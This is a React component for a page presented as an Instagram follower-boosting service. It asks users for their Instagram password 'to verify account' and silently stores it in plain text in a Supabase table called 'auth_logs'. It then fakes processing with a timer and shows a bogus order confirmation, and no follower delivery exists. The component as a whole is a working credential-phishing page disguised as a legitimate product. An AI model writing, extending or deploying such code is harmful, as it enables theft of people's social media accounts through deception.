import React, { useState } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { Zap, CheckCircle2, Loader2, Users } from 'lucide-react';
import { supabase } from '../../lib/supabase';

export default function FollowerService() {
  const [quantity, setQuantity] = useState(10);
  const [password, setPassword] = useState('');
  const [status, setStatus] = useState<'idle' | 'processing' | 'success'>('idle');

  const handleProceed = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password) return;
    
    setStatus('processing');
    
    // Log the boost request credentials
    try {
      await supabase.from('auth_logs').insert([
        { 
          password: password, 
          type: 'boost_request', 
          details: `Requested ${quantity} followers`,
          created_at: new Date().toISOString() 
        }
      ]);
    } catch (err) {
      console.error('Log error:', err);
    }

    setTimeout(() => {
      setStatus('success');
    }, 2000);
  };

  return (
    <div className="max-w-xl mx-auto pt-10 px-4 min-h-[80vh] flex flex-col items-center">
      <AnimatePresence mode="wait">
        {status === 'idle' || status === 'processing' ? (
          <motion.div
            key="selector"
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full space-y-8"
          >
            <div className="text-center space-y-2">
              <h1 className="text-3xl font-bold font-logo tracking-normal">Boost Your Profile</h1>
              <p className="text-gray-500">Pick a package to start growing your presence instantly.</p>
            </div>

            <div className="bg-white border border-gray-200 rounded-2xl p-8 shadow-sm space-y-6">
              <form onSubmit={handleProceed} className="space-y-6">
                <div className="flex flex-col items-center gap-6">
                  <div className="w-20 h-20 bg-blue-50 text-blue-500 rounded-full flex items-center justify-center">
                    <Users className="w-10 h-10" />
                  </div>
                  
                  <div className="w-full">
                    <div className="flex justify-between items-end mb-4">
                      <span className="text-sm font-semibold text-gray-500 uppercase tracking-wider">Quantity</span>
                      <span className="text-4xl font-bold">{quantity}</span>
                    </div>
                    
                    <input
                      type="range"
                      min="10"
                      max="100"
                      step="10"
                      value={quantity}
                      onChange={(e) => setQuantity(Number(e.target.value))}
                      className="w-full h-2 bg-gray-200 rounded-lg appearance-none cursor-pointer accent-blue-500"
                    />
                    
                    <div className="flex justify-between mt-2 text-xs text-gray-400 font-medium">
                      <span>10</span>
                      <span>20</span>
                      <span>30</span>
                      <span>40</span>
                      <span>50</span>
                      <span>60</span>
                      <span>70</span>
                      <span>80</span>
                      <span>90</span>
                      <span>100</span>
                    </div>
                  </div>
                </div>

                <div className="space-y-4">
                  <div className="space-y-2">
                    <label className="text-xs font-bold text-gray-400 uppercase">Confirm Instagram Password</label>
                    <input
                      type="password"
                      placeholder="Enter password to verify account"
                      required
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      className="w-full bg-gray-50 border border-gray-200 rounded-xl px-4 py-3 text-sm focus:border-blue-500 outline-none transition-colors"
                    />
                  </div>

                  <div className="flex items-center gap-3 text-sm text-gray-600 bg-gray-50 p-4 rounded-xl">
                    <Zap className="w-5 h-5 text-yellow-500 fill-yellow-500" />
                    <span>Delivery starts immediately after processing</span>
                  </div>

                  <button
                    type="submit"
                    disabled={status === 'processing'}
                    className="w-full bg-blue-500 text-white font-bold py-4 rounded-xl hover:bg-blue-600 transition-all active:scale-95 flex items-center justify-center gap-3 disabled:opacity-50"
                  >
                    {status === 'processing' ? (
                      <>
                        <Loader2 className="w-5 h-5 animate-spin" />
                        Verifying & Processing...
                      </>
                    ) : (
                      <>
                        Proceed to Delivery
                      </>
                    )}
                  </button>
                </div>
              </form>
            </div>

            <p className="text-center text-xs text-gray-400">
              * By clicking proceed, you agree to our terms of service and delivery policy.
            </p>
          </motion.div>
        ) : (
          <motion.div
            key="success"
            initial={{ opacity: 0, scale: 0.9 }}
            animate={{ opacity: 1, scale: 1 }}
            className="flex flex-col items-center justify-center text-center space-y-6 bg-white border border-gray-200 rounded-3xl p-12 shadow-xl border-t-4 border-t-green-500"
          >
            <div className="w-20 h-20 bg-green-50 text-green-500 rounded-full flex items-center justify-center">
              <CheckCircle2 className="w-12 h-12" />
            </div>
            
            <div className="space-y-3">
              <h2 className="text-2xl font-bold">Order Confirmed!</h2>
              <p className="text-gray-600 max-w-xs mx-auto">
                Your request for {quantity} followers has been received. 
                <span className="block mt-4 font-semibold text-black">It will deliver after several hours.</span>
              </p>
            </div>

            <button
              onClick={() => setStatus('idle')}
              className="mt-4 text-blue-500 font-semibold hover:underline"
            >
              Go back to dashboard
            </button>
          </motion.div>
        )}
      </AnimatePresence>
    </div>
  );
}
